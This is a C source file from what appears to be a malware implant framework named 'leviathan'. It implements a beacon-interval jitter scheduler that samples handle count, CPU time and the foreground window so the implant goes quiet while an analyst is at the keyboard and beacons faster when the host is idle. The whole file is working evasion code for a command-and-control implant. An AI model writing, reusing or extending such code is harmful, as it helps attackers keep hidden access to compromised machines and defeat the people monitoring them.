#include "../include/leviathan.h"
/*
 * circadian_jitter.c — self-tuning jitter scheduler. Beacon interval
 * oscillates with process activity (CPU, handle count, window foreground).
 * When host is busy (analyst on keyboard), implant goes silent. When
 * idle, ramps up.
 */
static u32 lv_jitter_ms=30000;
static u32 lv_last_handles=0;
static u32 lv_last_cpu=0;
u32 lv_stealth5_circadian_next(void){
 /* sample system: handle count + CPU usage + foreground window */
 HANDLE p=GetCurrentProcess();
 DWORD cnt;GetProcessHandleCount(p,&cnt);
 FILETIME ct,et,kt,ut,now;GetProcessTimes(p,&ct,&et,&kt,&ut);
 GetSystemTimeAsFileTime(&now);
 u64 cpu=((u64)ut.dwHighDateTime<<32|ut.dwLowDateTime)/1000;
 /* more handles and more CPU = analyst active → back off */
 u32 h_delta=(cnt>lv_last_handles)?(cnt-lv_last_handles):0;
 u32 c_delta=(cpu>lv_last_cpu)?(cpu-lv_last_cpu):0;
 lv_last_handles=cnt;lv_last_cpu=(u32)cpu;
 HWND fg=GetForegroundWindow();
 if(fg){/* someone at keyboard */lv_jitter_ms+=5000;}
 else{lv_jitter_ms=(lv_jitter_ms>2000)?lv_jitter_ms-1000:2000;}
 /* apply FNV-1a noise to spread it (no SHA) */
 u32 mix=0x811c9dc5;mix^=h_delta;mix*=0x01000193;mix^=c_delta;mix*=0x01000193;
 lv_jitter_ms+=(mix%2000);
 if(lv_jitter_ms<2000)lv_jitter_ms=2000;
 if(lv_jitter_ms>300000)lv_jitter_ms=300000;
 return lv_jitter_ms;
}
